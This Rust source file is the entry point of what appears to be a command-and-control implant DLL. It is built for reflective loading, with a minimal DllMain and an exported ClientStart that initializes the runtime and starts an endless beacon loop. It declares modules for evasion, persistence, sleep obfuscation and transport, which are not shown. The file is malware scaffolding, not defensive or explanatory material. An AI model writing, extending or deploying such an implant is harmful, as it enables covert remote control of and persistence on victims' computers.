//! DLL entry point for reflective loading.
//!
//! IMPORTANT: DllMain must be minimal — NO Rust runtime initialization
//! (tracing, thread spawning, etc.) because Windows restricts TLS with
//! destructors during DLL_PROCESS_ATTACH. The actual client startup
//! happens in the exported `ClientStart` function, called by the
//! reflective loader AFTER DllMain returns.

#![allow(non_camel_case_types)]
#![allow(unsafe_op_in_unsafe_fn)]
#![allow(unused_variables)]
#![allow(clippy::upper_case_acronyms)]
#![allow(clippy::missing_transmute_annotations)]
#![allow(clippy::manual_find)]
#![allow(clippy::field_reassign_with_default)]
#![allow(clippy::type_complexity)]
#![allow(clippy::too_many_arguments)]
#![allow(clippy::fn_to_numeric_cast)]

mod bench;
mod conditions;
mod config;
pub mod debug_log;
mod dispatcher;
mod evasion;
mod persistence;
pub mod plugins;
pub mod sleep_obf;
mod sys;
mod transport;
pub mod client_main;

use std::ffi::c_void;

#[cfg(windows)]
pub(crate) struct SchedulerPeriodGuard;

#[cfg(windows)]
impl SchedulerPeriodGuard {
    pub(crate) fn new() -> Self {
        unsafe {
            let _ = windows::Win32::Media::timeBeginPeriod(1);
        }
        Self
    }
}

#[cfg(windows)]
impl Drop for SchedulerPeriodGuard {
    fn drop(&mut self) {
        unsafe {
            let _ = windows::Win32::Media::timeEndPeriod(1);
        }
    }
}

/// DLL entry point — MUST be minimal.
///
/// Only stores the DLL base address. No Rust runtime initialization
/// (no tracing, no thread spawning, no allocations with TLS destructors)
/// because Windows aborts with "System allocator may not use TLS with
/// destructors" if we try.
#[unsafe(no_mangle)]
pub extern "system" fn DllMain(
    dll_module: *mut c_void,
    call_reason: u32,
    _reserved: *mut c_void,
) -> i32 {
    const DLL_PROCESS_ATTACH: u32 = 1;

    if call_reason == DLL_PROCESS_ATTACH {
        // ONLY store the base address — nothing else!
        client_main::set_base(dll_module);
    }
    1 // TRUE
}

/// Exported start function called by the reflective loader on a fresh thread.
///
/// Receives the DLL base address (since DllMain is skipped), initializes
/// the Rust runtime, and spawns the beacon loop. Runs on a CreateThread-
/// created thread so TLS with destructors works without restrictions.
#[unsafe(no_mangle)]
pub extern "C" fn ClientStart(dll_base: *mut c_void) {
    // Use println! for diagnostics (not tracing — it might not be initialized yet)
    println!("[CLIENT] ClientStart entered, dll_base={:p}", dll_base);

    // Store DLL base for sleep masking
    if !dll_base.is_null() {
        client_main::set_base(dll_base);
        println!("[CLIENT] DLL base stored");
    }

    println!("[CLIENT] Initializing tracing...");
    use tracing_subscriber::{fmt, layer::SubscriberExt, util::SubscriberInitExt};

    let _ = tracing_subscriber::registry()
        .with(fmt::layer().with_target(false).with_thread_ids(true))
        .try_init();

    println!("[CLIENT] Initializing rustls...");
    let _ = rustls::crypto::ring::default_provider().install_default();

    println!("[CLIENT] Starting client_main::run()...");
    // Run the client directly on this thread (it loops forever).
    // No need to spawn another thread — we're already on a dedicated thread.
    client_main::run();

    // Should never reach here (run() loops forever)
    println!("[CLIENT] client_main::run() returned unexpectedly!");
}
